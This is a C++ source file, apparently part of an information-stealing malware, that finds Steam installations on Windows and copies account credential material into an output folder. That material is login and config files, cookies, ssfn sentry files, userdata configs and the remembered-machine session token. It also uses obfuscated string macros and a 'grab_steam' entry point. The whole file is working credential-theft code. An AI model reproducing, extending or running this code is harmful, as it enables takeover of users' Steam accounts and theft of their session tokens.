#include "steam.h"
#include "file_utils.h"

#include <tlhelp32.h>

#include <algorithm>
#include <cctype>
#include <string>
#include <vector>

namespace {

std::wstring registry_string(HKEY root, const wchar_t* subkey,
                             const wchar_t* value) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_READ, &key) != ERROR_SUCCESS) {
        return {};
    }

    wchar_t buffer[32768] = {};
    DWORD size = sizeof(buffer) - sizeof(wchar_t);
    DWORD type = 0;
    const LONG result =
        RegQueryValueExW(key, value, nullptr, &type,
                         reinterpret_cast<BYTE*>(buffer), &size);
    RegCloseKey(key);
    if (result != ERROR_SUCCESS || (type != REG_SZ && type != REG_EXPAND_SZ)) {
        return {};
    }
    buffer[size / sizeof(wchar_t)] = L'\0';
    return buffer;
}

std::wstring running_process_directory(const wchar_t* exe_name) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return {};

    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, exe_name) != 0) continue;
            HANDLE process =
                OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
                            entry.th32ProcessID);
            if (!process) continue;

            wchar_t path[32768] = {};
            DWORD size = static_cast<DWORD>(std::size(path));
            const BOOL ok =
                QueryFullProcessImageNameW(process, 0, path, &size);
            CloseHandle(process);
            if (!ok) continue;
            CloseHandle(snapshot);

            std::wstring result(path, size);
            const size_t separator = result.find_last_of(L"\\/");
            return separator == std::wstring::npos
                ? std::wstring()
                : result.substr(0, separator);
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
    return {};
}

std::vector<std::wstring> steam_roots() {
    std::vector<std::wstring> roots;
    auto add = [&roots](const std::wstring& root) {
        if (root.empty()) return;
        for (const auto& existing : roots) {
            if (_wcsicmp(existing.c_str(), root.c_str()) == 0) return;
        }
        roots.push_back(root);
    };

    add(registry_string(HKEY_CURRENT_USER, L"Software\\Valve\\Steam",
                        L"SteamPath"));
    add(registry_string(HKEY_LOCAL_MACHINE,
                        L"SOFTWARE\\WOW6432Node\\Valve\\Steam",
                        L"InstallPath"));
    add(registry_string(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Valve\\Steam",
                        L"InstallPath"));
    add(running_process_directory(L"steam.exe"));

    const std::wstring program_files =
        get_known_folder(CSIDL_PROGRAM_FILES);
    const std::wstring program_files_x86 =
        get_known_folder(CSIDL_PROGRAM_FILESX86);
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring roaming = get_known_folder(CSIDL_APPDATA);
    add(join_path(program_files, L"Steam"));
    add(join_path(program_files_x86, L"Steam"));
    add(join_path(local, L"Steam"));
    add(join_path(roaming, L"Steam"));
    return roots;
}

std::string extract_quoted_value(const std::string& text,
                                 const std::string& key,
                                 size_t start = 0) {
    const size_t key_position = text.find("\"" + key + "\"", start);
    if (key_position == std::string::npos) return {};

    size_t first = text.find('"', key_position + key.size() + 2);
    if (first == std::string::npos) return {};
    const size_t end = text.find('"', first + 1);
    if (end == std::string::npos) return {};
    return text.substr(first + 1, end - first - 1);
}

std::string extract_steam_id(const std::string& loginusers) {
    const size_t users = loginusers.find("\"users\"");
    if (users == std::string::npos) return {};

    size_t position = users;
    while ((position = loginusers.find('"', position + 1)) !=
           std::string::npos) {
        const size_t end = loginusers.find('"', position + 1);
        if (end == std::string::npos) return {};
        const std::string candidate =
            loginusers.substr(position + 1, end - position - 1);
        if (candidate.size() == 17 &&
            std::all_of(candidate.begin(), candidate.end(),
                        [](unsigned char ch) { return std::isdigit(ch); })) {
            return candidate;
        }
        position = end;
    }
    return {};
}

void copy_steam_account_data(const std::wstring& root,
                             const std::wstring& destination) {
    const std::wstring copied_config = join_path(destination, L"config");
    copy_file_if_exists(join_path(root, L"config\\loginusers.vdf"),
                        join_path(copied_config, L"loginusers.vdf"));
    copy_file_if_exists(join_path(root, L"config\\config.vdf"),
                        join_path(copied_config, L"config.vdf"));
    copy_file_if_exists(join_path(root, XOBFW(L"config\\htmlcache\\Cookies")),
                        join_path(copied_config, XOBFW(L"htmlcache\\Cookies")));
    copy_file_if_exists(join_path(root, XOBFW(L"config\\htmlcache\\Local State")),
                        join_path(copied_config, XOBFW(L"htmlcache\\Local State")));

    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(root, XOBFW(L"ssfn*")).c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            copy_file_if_exists(
                join_path(root, data.cFileName),
                join_path(join_path(destination, XOBFW(L"ssfn")), data.cFileName));
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }

    const std::wstring userdata = join_path(root, L"userdata");
    find = FindFirstFileW(join_path(userdata, L"*").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (!(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
                wcscmp(data.cFileName, L".") == 0 ||
                wcscmp(data.cFileName, L"..") == 0) {
                continue;
            }
            copy_directory(
                join_path(join_path(userdata, data.cFileName), L"config"),
                join_path(join_path(destination, L"userdata"),
                          data.cFileName + std::wstring(L"\\config")));
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
}

void write_account_summary(const std::wstring& destination) {
    std::vector<BYTE> login_bytes;
    if (!read_all_bytes(join_path(destination, L"config\\loginusers.vdf"),
                        login_bytes)) {
        return;
    }
    const std::string login(login_bytes.begin(), login_bytes.end());
    const std::string steam_id = extract_steam_id(login);
    const std::string account = extract_quoted_value(login, "AccountName");
    const std::string persona = extract_quoted_value(login, "PersonaName");

    std::string summary;
    if (!steam_id.empty()) summary += "SteamID=" + steam_id + "\r\n";
    if (!account.empty()) summary += "AccountName=" + account + "\r\n";
    if (!persona.empty()) summary += "PersonaName=" + persona + "\r\n";
    if (!summary.empty()) {
        write_utf8_file(join_path(destination, L"account.txt"), summary);
    }

    std::vector<BYTE> config_bytes;
    if (!read_all_bytes(join_path(destination, L"config\\config.vdf"),
                        config_bytes)) {
        return;
    }
    const std::string config(config_bytes.begin(), config_bytes.end());
    const std::string marker_text = "\"RememberedMachineID\"";
    const size_t marker = config.find(marker_text);
    if (marker == std::string::npos) return;

    size_t key_start = config.find('"', marker + marker_text.size());
    if (key_start == std::string::npos) return;
    size_t key_end = config.find('"', key_start + 1);
    if (key_end == std::string::npos) return;
    const size_t value_start = config.find('"', key_end + 1);
    if (value_start == std::string::npos) return;
    const size_t value_end = config.find('"', value_start + 1);
    if (value_end == std::string::npos) return;

    const std::string machine_key =
        config.substr(key_start + 1, key_end - key_start - 1);
    const std::string machine_token =
        config.substr(value_start + 1, value_end - value_start - 1);
    if (machine_token.empty()) return;

    const std::wstring authentication =
        join_path(destination, L"authentication");
    ensure_directory(authentication);
    write_utf8_file(join_path(authentication, L"remembered_machine.jwt"),
                    machine_token + "\r\n");
    write_utf8_file(join_path(authentication, L"remembered_machine_id.txt"),
                    machine_key + "\r\n");
}

}  // namespace

bool capture_steam_root(const std::wstring& root,
                        const std::wstring& destination) {
    if (!file_exists(join_path(root, L"config\\loginusers.vdf"))) return false;
    if (!ensure_directory(destination)) return false;
    copy_steam_account_data(root, destination);
    write_account_summary(destination);
    return true;
}

bool grab_steam(const std::wstring& out_dir) {
    for (const auto& root : steam_roots()) {
        if (!file_exists(join_path(root, L"config\\loginusers.vdf"))) continue;

        const std::wstring destination = join_path(out_dir, L"steam");
        return capture_steam_root(root, destination);
    }
    return false;
}
